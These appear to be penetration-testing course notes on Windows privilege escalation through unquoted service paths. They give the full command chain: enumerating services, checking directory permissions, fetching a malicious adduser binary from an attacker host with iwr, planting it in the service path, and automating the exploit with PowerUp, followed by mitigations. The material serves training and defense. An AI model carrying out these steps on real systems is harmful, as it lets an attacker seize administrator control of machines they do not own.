## 🔥 17.2.3 Unquoted Service Paths

### 🎯 Objective
- Abuse services with unquoted binary paths and space-containing directories
- Gain privilege escalation by hijacking executable resolution order

---

### 🧠 Concept

Windows uses `CreateProcess()` to start services. If the binary path isn't quoted **and** contains spaces, Windows guesses the executable location in this order:

```
C:\Program.exe
C:\Program Files\My.exe
C:\Program Files\My Program\My.exe
C:\Program Files\My Program\My Service\service.exe
```

If you can drop a **malicious binary** in any of the above guessed locations, it'll be executed **with the service’s privileges**, often SYSTEM.

---

### 🧪 Enumeration

```powershell
Get-CimInstance -ClassName win32_service | Select Name,State,PathName
```

```cmd
wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /v """
```

📌 Look for services with:
- Spaces in path
- No quotes
- Writable parent dirs

---

### 🔎 Confirm Permissions

```powershell
icacls "C:\Program Files\Enterprise Apps"
```

📌 If `BUILTIN\Users` or `Authenticated Users` have `(W)` → target is writable

---

### ✅ Check Service Access

```powershell
Start-Service GammaService
Stop-Service GammaService
```

---

### 🛠️ Payload Setup

#### On Kali

```bash
# Compile adduser.exe
# Start a web server
python3 -m http.server
```

#### On Victim

```powershell
# Download & rename payload
iwr -uri http://<kali_ip>/adduser.exe -Outfile Current.exe

# Move to vulnerable path
copy .\Current.exe 'C:\Program Files\Enterprise Apps\Current.exe'
```

---

### 🚀 Trigger Execution

```powershell
Start-Service GammaService
```

```powershell
net user
net localgroup administrators
```

📌 Expected: new user (e.g., `dave2`) added to `Administrators`

---

### 🧹 Cleanup

```powershell
Stop-Service GammaService
Remove-Item "C:\Program Files\Enterprise Apps\Current.exe"
```

---

### 🧰 PowerUp Automation

```powershell
# Download & import PowerUp
iwr http://<kali_ip>/PowerUp.ps1 -Outfile PowerUp.ps1
. .\PowerUp.ps1

# Identify vulnerable services
Get-UnquotedService

# Exploit
Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"
Restart-Service GammaService
```

```powershell
net user
net localgroup administrators
```

📌 User `john` with password `Password123!` is added to Administrators group

---

### 📌 Summary

| Step                | Command/Tool                       | Purpose                                   |
|---------------------|------------------------------------|-------------------------------------------|
| Enumerate services  | `Get-CimInstance`, `wmic`          | Find unquoted paths                       |
| Check perms         | `icacls`                           | Check for writeable path                  |
| Confirm control     | `Start-Service`, `Stop-Service`    | Ensure user can restart service           |
| Deliver payload     | `iwr`, `copy`                      | Deploy malicious binary                   |
| Trigger + verify    | `Start-Service`, `net user`        | Confirm payload execution                 |
| Automate it         | PowerUp `Get-UnquotedService`      | Identify vulnerable services automatically |
| Exploit it          | PowerUp `Write-ServiceBinary`      | Automate payload execution                |

---

### 📚 Notes

- Exploitable only if service binary **has spaces**, **no quotes**, and you have write access to one of the guessed directories.
- Common default locations (like `C:\`) usually not writeable by low-priv users.
- Works best in poorly secured environments or legacy apps.

---

### 🛑 Mitigation (Blue Team)

- Always quote paths in service configs
- Use secure ACLs for service directories
- Audit regularly for unquoted paths
